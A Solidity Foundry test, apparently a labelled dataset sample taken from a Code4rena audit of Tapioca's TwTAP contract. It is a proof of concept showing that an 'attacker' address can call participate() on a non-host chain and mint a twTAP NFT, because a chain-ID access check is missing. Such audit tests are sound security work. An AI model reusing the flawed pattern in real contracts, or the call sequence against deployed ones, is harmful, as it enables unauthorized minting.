// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2023-07-tapioca__H19
// Bug: TwTAP.participate() lacks a host-chain access control check (block.chainid == HOST_CHAIN_ID).
// Test sets block.chainid != HOST_CHAIN_ID and shows an unauthorized caller can call participate() on a non-host chain and mint a twTAP NFT.
pragma solidity ^0.8.18;

import "forge-std/Test.sol";
import {TwTAP} from "../../contracts/code4rena/2023-07-tapioca/H19_TwTAP.sol";

contract MockTapOFT {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "insufficient balance");
        require(allowance[from][msg.sender] >= amount, "insufficient allowance");
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract TwTAPPocTest is Test {
    TwTAP public twTap;
    MockTapOFT public tapOFT;
    address public owner = makeAddr("owner");
    address public attacker = makeAddr("attacker");

    uint256 constant HOST_CHAIN_ID = 1;
    uint256 constant FOREIGN_CHAIN_ID = 42161;

    function setUp() public {
        // Simulate deployment on a non-host chain (e.g. Arbitrum) while HOST_CHAIN_ID is Ethereum (1)
        vm.chainId(FOREIGN_CHAIN_ID);
        tapOFT = new MockTapOFT();
        twTap = new TwTAP(
            payable(address(tapOFT)),
            owner,
            makeAddr("lzEndpoint"),
            HOST_CHAIN_ID,
            200_000
        );
    }

    function test_participate_nonHostChainMint() public {
        uint256 lockAmount = 100e18;
        uint256 duration = twTap.EPOCH_DURATION();

        assertEq(twTap.HOST_CHAIN_ID(), HOST_CHAIN_ID);
        assertTrue(block.chainid != twTap.HOST_CHAIN_ID());

        tapOFT.mint(attacker, lockAmount);
        vm.startPrank(attacker);
        tapOFT.approve(address(twTap), lockAmount);
        uint256 tokenId = twTap.participate(attacker, lockAmount, duration);
        vm.stopPrank();

        assertEq(tokenId, 1);
        assertEq(twTap.mintedTWTap(), 1);
        assertEq(twTap.ownerOf(tokenId), attacker);
    }
}
